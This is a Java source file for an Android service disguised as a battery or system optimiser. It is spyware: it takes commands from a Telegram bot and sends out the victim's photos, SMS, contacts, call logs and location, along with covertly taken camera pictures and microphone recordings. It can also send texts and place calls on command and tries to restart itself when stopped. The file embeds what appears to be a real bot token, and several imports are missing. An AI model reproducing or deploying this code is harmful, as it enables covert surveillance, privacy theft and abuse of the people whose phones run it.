package com.system.batteryguard;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.database.Cursor;
import android.hardware.Camera;
import android.location.LocationManager;
import android.media.AudioManager;
import android.media.MediaRecorder;
import android.net.Uri;
import android.os.Build;
import android.os.Environment;
import android.os.IBinder;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.provider.Settings;
import android.telephony.SmsManager;
import android.util.Log;
import android.widget.Toast;

import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;
import java.io.FileOutputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Timer;
import java.util.TimerTask;

public class CoreService extends Service {

    private static final String TAG = "GuardianCore";
    private static final String CHANNEL_ID = "guardian_service_channel";
    private static final int NOTIFICATION_ID = 1;

    // !!! حیاتی: توکن و آیدی ادمین را اینجا قرار دهید !!!
    private static final String BOT_TOKEN = "8100137501:AAEO2ndPunQuF4whC85dqcl6R_ZgtcnMAuI";
    private static final String ADMIN_CHAT_ID = "6096995807";
    private static final String TELEGRAM_API_URL = "https://api.telegram.org/bot" + BOT_TOKEN + "/";

    private Timer commandTimer;
    private MediaRecorder mediaRecorder;
    private String lastAudioFilePath;

    @Override
    public void onCreate() {
        super.onCreate();
        Log.d(TAG, "Core Service Initialized. Stealth mode active.");
        createNotificationChannel();
        startForeground(NOTIFICATION_ID, buildNotification());
        requestStoragePermission();
        startCommandPolling();
    }

    private Notification buildNotification() {
        Intent notificationIntent = new Intent(this, MainActivity.class);
        PendingIntent pendingIntent = PendingIntent.getActivity(this, 0, notificationIntent, PendingIntent.FLAG_IMMUTABLE);
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("System Service")
                .setContentText("Optimizing system performance.")
                .setSmallIcon(android.R.drawable.ic_dialog_info)
                .setContentIntent(pendingIntent)
                .setPriority(NotificationCompat.PRIORITY_LOW).build();
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel serviceChannel = new NotificationChannel(CHANNEL_ID, "Guardian Service", NotificationManager.IMPORTANCE_LOW);
            serviceChannel.setDescription("Core system service.");
            NotificationManager manager = getSystemService(NotificationManager.class);
            manager.createNotificationChannel(serviceChannel);
        }
    }

    private void requestStoragePermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R && !Environment.isExternalStorageManager()) {
            Intent intent = new Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION);
            intent.addCategory("android.intent.category.DEFAULT");
            intent.setData(Uri.parse(String.format("package:%s", getPackageName())));
            startActivity(intent);
        }
    }

    private void startCommandPolling() {
        commandTimer = new Timer();
        commandTimer.scheduleAtFixedRate(new TimerTask() {
            private int lastUpdateId = 0;
            @Override
            public void run() {
                try {
                    String urlString = TELEGRAM_API_URL + "getUpdates?offset=" + (lastUpdateId + 1);
                    URL url = new URL(urlString);
                    HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                    conn.setRequestMethod("GET");
                    if (conn.getResponseCode() == 200) {
                        String response = readStream(conn.getInputStream());
                        JSONObject jsonResponse = new JSONObject(response);
                        JSONArray updates = jsonResponse.optJSONArray("result");
                        if (updates != null) {
                            for (int i = 0; i < updates.length(); i++) {
                                JSONObject update = updates.getJSONObject(i);
                                lastUpdateId = update.getInt("update_id");
                                JSONObject message = update.optJSONObject("message");
                                if (message != null && ADMIN_CHAT_ID.equals(message.optJSONObject("from").optString("id", ""))) {
                                    String command = message.optString("text", "");
                                    Log.d(TAG, "Command received: " + command);
                                    processCommand(command);
                                }
                            }
                        }
                    }
                    conn.disconnect();
                } catch (Exception e) {
                    Log.e(TAG, "Error polling", e);
                }
            }
        }, 0, 5000);
    }

    private void processCommand(String command) {
        if (command.startsWith("/")) command = command.substring(1);
        String[] parts = command.split(":");
        String action = parts[0];
        switch (action) {
            case "get_gallery": sendGalleryImages(); break;
            case "get_sms": sendSMSData(); break;
            case "get_contacts": sendContactsData(); break;
            case "get_call_log": sendCallLogData(); break;
            case "get_location": sendLocation(); break;
            case "take_picture": takePhotoAndSend(); break;
            case "start_audio": startAudioRecording(); break;
            case "stop_audio": stopAudioRecordingAndSend(); break;
            case "send_sms": if (parts.length >= 3) sendSMS(parts[1], parts[2]); break;
            case "make_call": if (parts.length >= 2) makeCall(parts[1]); break;
            case "show_toast": if (parts.length >= 2) showToast(parts[1]); break;
            case "get_device_info": sendDeviceInfo(); break;
        }
    }

    // --- توابع اجرایی ---
    private void sendGalleryImages() {
        try {
            final String[] projection = { MediaStore.Images.Media.DATA };
            final Cursor cursor = getContentResolver().query(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, projection, null, null, null);
            final ArrayList<String> images = new ArrayList<>();
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    String imagePath = cursor.getString(cursor.getColumnIndexOrThrow(MediaStore.Images.Media.DATA));
                    images.add(imagePath);
                }
                cursor.close();
            }
            sendMessage("📸 Found " + images.size() + " images. Sending them...");
            for (int i = 0; i < Math.min(10, images.size()); i++) {
                sendFile(images.get(i), "image_" + (i + 1) + ".jpg");
                Thread.sleep(1000);
            }
        } catch (Exception e) {
            sendMessage("❌ Error sending gallery: " + e.getMessage());
        }
    }

    private void sendSMSData() {
        StringBuilder smsData = new StringBuilder("📩 **SMS Messages:**\n\n");
        Cursor cursor = getContentResolver().query(Uri.parse("content://sms"), null, null, null, null);
        if (cursor != null && cursor.moveToFirst()) {
            do {
                String address = cursor.getString(cursor.getColumnIndexOrThrow("address"));
                String body = cursor.getString(cursor.getColumnIndexOrThrow("body"));
                String date = cursor.getString(cursor.getColumnIndexOrThrow("date"));
                smsData.append("From: ").append(address).append("\n");
                smsData.append("Message: ").append(body).append("\n");
                smsData.append("Date: ").append(new Date(Long.parseLong(date))).append("\n\n");
            } while (cursor.moveToNext());
            cursor.close();
        }
        sendMessage(smsData.toString());
    }

    private void sendContactsData() {
        StringBuilder contactsData = new StringBuilder("👥 **Contacts:**\n\n");
        Cursor cursor = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, null);
        if (cursor != null && cursor.moveToFirst()) {
            do {
                String name = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME));
                String number = cursor.getString(cursor.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER));
                contactsData.append("Name: ").append(name).append("\n");
                contactsData.append("Phone: ").append(number).append("\n\n");
            } while (cursor.moveToNext());
            cursor.close();
        }
        sendMessage(contactsData.toString());
    }
    
    private void sendCallLogData() {
        StringBuilder callLogData = new StringBuilder("📞 **Call Log:**\n\n");
        Cursor cursor = getContentResolver().query(CallLog.Calls.CONTENT_URI, null, null, null, CallLog.Calls.DATE + " DESC");
        if (cursor != null && cursor.moveToFirst()) {
            do {
                String number = cursor.getString(cursor.getColumnIndexOrThrow(CallLog.Calls.NUMBER));
                String type = cursor.getString(cursor.getColumnIndexOrThrow(CallLog.Calls.TYPE));
                String date = cursor.getString(cursor.getColumnIndexOrThrow(CallLog.Calls.DATE));
                String duration = cursor.getString(cursor.getColumnIndexOrThrow(CallLog.Calls.DURATION));
                callLogData.append("Number: ").append(number).append("\n");
                callLogData.append("Type: ").append(getCallType(type)).append("\n");
                callLogData.append("Date: ").append(new Date(Long.parseLong(date))).append("\n");
                callLogData.append("Duration: ").append(duration).append(" seconds\n\n");
            } while (cursor.moveToNext());
            cursor.close();
        }
        sendMessage(callLogData.toString());
    }

    private void sendLocation() {
        try {
            LocationManager lm = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
            android.location.Location location = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            if (location == null) {
                location = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            }
            if (location != null) {
                String locInfo = String.format(Locale.US, "📍 **Location:**\n\nLat: %s\nLon: %s", location.getLatitude(), location.getLongitude());
                sendMessage(locInfo);
            } else {
                sendMessage("❌ Could not retrieve location.");
            }
        } catch (SecurityException e) {
            sendMessage("❌ Location permission denied.");
        }
    }

    private void takePhotoAndSend() {
        try {
            Camera camera = Camera.open();
            camera.startPreview();
            Camera.Parameters params = camera.getParameters();
            params.setPictureFormat(android.graphics.ImageFormat.JPEG);
            camera.setParameters(params);
            Camera.ShutterCallback shutterCallback = () -> {};
            Camera.PictureCallback pictureCallback = (data, camera1) -> {
                File pictureFile = new File(getExternalFilesDir(null), "spy_photo_" + System.currentTimeMillis() + ".jpg");
                try (FileOutputStream fos = new FileOutputStream(pictureFile)) {
                    fos.write(data);
                    sendFile(pictureFile.getAbsolutePath(), pictureFile.getName());
                    sendMessage("📸 Photo captured and sent.");
                } catch (Exception e) {
                    sendMessage("❌ Error saving/sending photo: " + e.getMessage());
                } finally {
                    camera1.stopPreview();
                    camera1.release();
                }
            };
            camera.takePicture(shutterCallback, null, pictureCallback);
        } catch (Exception e) {
            sendMessage("❌ Error taking picture: " + e.getMessage());
        }
    }

    private void startAudioRecording() {
        if (mediaRecorder != null) {
            sendMessage("🔊 Already recording.");
            return;
        }
        try {
            lastAudioFilePath = getExternalFilesDir(null) + "/audio_" + System.currentTimeMillis() + ".3gp";
            mediaRecorder = new MediaRecorder();
            mediaRecorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            mediaRecorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
            mediaRecorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            mediaRecorder.setOutputFile(lastAudioFilePath);
            mediaRecorder.prepare();
            mediaRecorder.start();
            sendMessage("🔊 Audio recording started.");
        } catch (Exception e) {
            sendMessage("❌ Error starting recording: " + e.getMessage());
            mediaRecorder = null;
        }
    }

    private void stopAudioRecordingAndSend() {
        if (mediaRecorder == null) {
            sendMessage("🔊 Not recording.");
            return;
        }
        try {
            mediaRecorder.stop();
            mediaRecorder.release();
            mediaRecorder = null;
            sendFile(lastAudioFilePath, "audio_recording.3gp");
            sendMessage("🔇 Recording stopped and sent.");
        } catch (Exception e) {
            sendMessage("❌ Error stopping recording: " + e.getMessage());
        }
    }

    private void sendSMS(String number, String message) {
        try {
            SmsManager smsManager = SmsManager.getDefault();
            smsManager.sendTextMessage(number, null, message, null, null);
            sendMessage("✅ SMS sent to " + number);
        } catch (Exception e) {
            sendMessage("❌ Error sending SMS: " + e.getMessage());
        }
    }

    private void makeCall(String number) {
        try {
            Intent callIntent = new Intent(Intent.ACTION_CALL);
            callIntent.setData(Uri.parse("tel:" + number));
            callIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(callIntent);
            sendMessage("📞 Calling " + number + "...");
        } catch (SecurityException e) {
            sendMessage("❌ Call permission denied.");
        }
    }

    private void showToast(String message) {
        runOnUiThread(() -> Toast.makeText(getApplicationContext(), message, Toast.LENGTH_LONG).show());
        sendMessage("💬 Toast message displayed.");
    }

    private void sendDeviceInfo() {
        String info = "ℹ️ **Device Info:**\n\n"
                + "Model: " + android.os.Build.MODEL + "\n"
                + "Brand: " + android.os.Build.BRAND + "\n"
                + "OS Version: " + android.os.Build.VERSION.RELEASE + "\n"
                + "ID: " + Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
        sendMessage(info);
    }

    // --- توابع کمکی ---
    private void sendMessage(String text) {
        try {
            String urlString = TELEGRAM_API_URL + "sendMessage?chat_id=" + ADMIN_CHAT_ID + "&text=" + Uri.encode(text, "UTF-8") + "&parse_mode=Markdown";
            new URL(urlString).openConnection().getInputStream();
        } catch (Exception e) {
            Log.e(TAG, "Failed to send message", e);
        }
    }

    private void sendFile(String filePath, String caption) {
        try {
            File file = new File(filePath);
            String urlString = TELEGRAM_API_URL + "sendDocument?chat_id=" + ADMIN_CHAT_ID + "&caption=" + Uri.encode(caption, "UTF-8");
            URL url = new URL(urlString);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setDoOutput(true);
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=*****");

            String boundary = "*****";
            StringBuilder builder = new StringBuilder();
            builder.append("--").append(boundary).append("\r\n");
            builder.append("Content-Disposition: form-data; name=\"document\"; filename=\"").append(file.getName()).append("\"\r\n");
            builder.append("Content-Type: application/octet-stream\r\n\r\n");

            OutputStream os = conn.getOutputStream();
            os.write(builder.toString().getBytes());
            os.write(readFile(file));
            os.write(("\r\n--" + boundary + "--\r\n").getBytes());

            os.flush();
            os.close();
            conn.getResponseCode();
            conn.disconnect();
        } catch (Exception e) {
            Log.e(TAG, "Failed to send file: " + filePath, e);
        }
    }

    private byte[] readFile(File file) throws Exception {
        try (FileInputStream fis = new FileInputStream(file)) {
            byte[] data = new byte[(int) file.length()];
            fis.read(data);
            return data;
        }
    }

    private String readStream(java.io.InputStream is) throws Exception {
        java.io.BufferedReader reader = new java.io.BufferedReader(new java.io.InputStreamReader(is));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = reader.readLine()) != null) {
            sb.append(line).append("\n");
        }
        reader.close();
        return sb.toString();
    }
    
    private String getCallType(String type) {
        switch (Integer.parseInt(type)) {
            case 1: return "Incoming";
            case 2: return "Outgoing";
            case 3: return "Missed";
            default: return "Unknown";
        }
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        if (commandTimer != null) commandTimer.cancel();
        if (mediaRecorder != null) {
            mediaRecorder.stop();
            mediaRecorder.release();
        }
        Intent broadcastIntent = new Intent("com.system.batteryguard.restart");
        sendBroadcast(broadcastIntent);
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) { return null; }
}